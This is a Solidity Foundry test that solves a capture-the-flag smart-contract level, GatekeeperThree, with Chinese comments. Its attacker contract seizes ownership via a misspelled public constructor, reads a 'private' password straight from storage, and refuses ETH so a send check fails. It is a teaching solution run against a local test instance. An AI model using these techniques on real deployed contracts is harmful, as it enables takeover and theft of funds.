// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {GatekeeperThree, SimpleTrick} from "../src/levels/GatekeeperThree.sol";
import {GatekeeperThreeFactory} from "../src/levels/GatekeeperThreeFactory.sol";

// 攻击合约：故意不写 receive —— gateThree 要求 owner.send() 失败
contract GatekeeperThreeAttacker {
    function prepare(GatekeeperThree instance) external {
        // ① construct0r 拼写错误（真构造函数是 construct0r 的"0"）→ 公共函数，夺 owner
        instance.construct0r();
        // ② 部署 SimpleTrick（password = block.timestamp，稍后从 storage 读）
        instance.createTrick();
    }

    function enter(GatekeeperThree instance, uint256 password) external {
        // ③ 用偷来的 password 打开 allowEntrance
        instance.getAllowance(password);
        // ④ 充值 0.002 ether：gateThree 需要余额 > 0.001
        payable(address(instance)).transfer(0.002 ether);
        // ⑤ 闯关：msg.sender = 本合约 = owner；tx.origin = 外部调用者 ≠ owner；
        //    owner.send 失败（本合约无 receive）
        instance.enter();
    }
}

// Level 28: GatekeeperThree
// gateOne: 拼错名的构造函数 → 夺 owner；gateTwo: 读 storage 偷 private password
// gateThree: 充值 + 攻击合约故意不收 ETH 让 send 失败
contract Level28_GatekeeperThree_Test is Test {
    GatekeeperThreeFactory public factory;
    GatekeeperThree public instance;

    function setUp() public {
        factory = new GatekeeperThreeFactory();
        instance = GatekeeperThree(payable(factory.createInstance(address(this))));
        assertEq(instance.entrant(), address(0), "entrant should start empty");
    }

    function test_Solve() public {
        GatekeeperThreeAttacker attacker = new GatekeeperThreeAttacker();
        vm.deal(address(attacker), 0.01 ether);

        // 阶段 1：夺 owner + 部署 trick
        attacker.prepare(instance);
        assertEq(instance.owner(), address(attacker), "owner not taken");

        // 阶段 2：读 SimpleTrick 的 private password（slot 2：target=0, trick=1, password=2）
        SimpleTrick trick = instance.trick();
        uint256 password = uint256(vm.load(address(trick), bytes32(uint256(2))));
        assertEq(password, block.timestamp, "password should be deploy timestamp");

        // 阶段 3：闯关（Foundry 测试的 tx.origin 是 runner 固定地址，非测试合约）
        attacker.enter(instance, password);

        assertEq(instance.entrant(), tx.origin, "entrant not set to tx.origin");
        assertTrue(
            factory.validateInstance(payable(address(instance)), tx.origin),
            "level 28 not cleared"
        );
    }
}
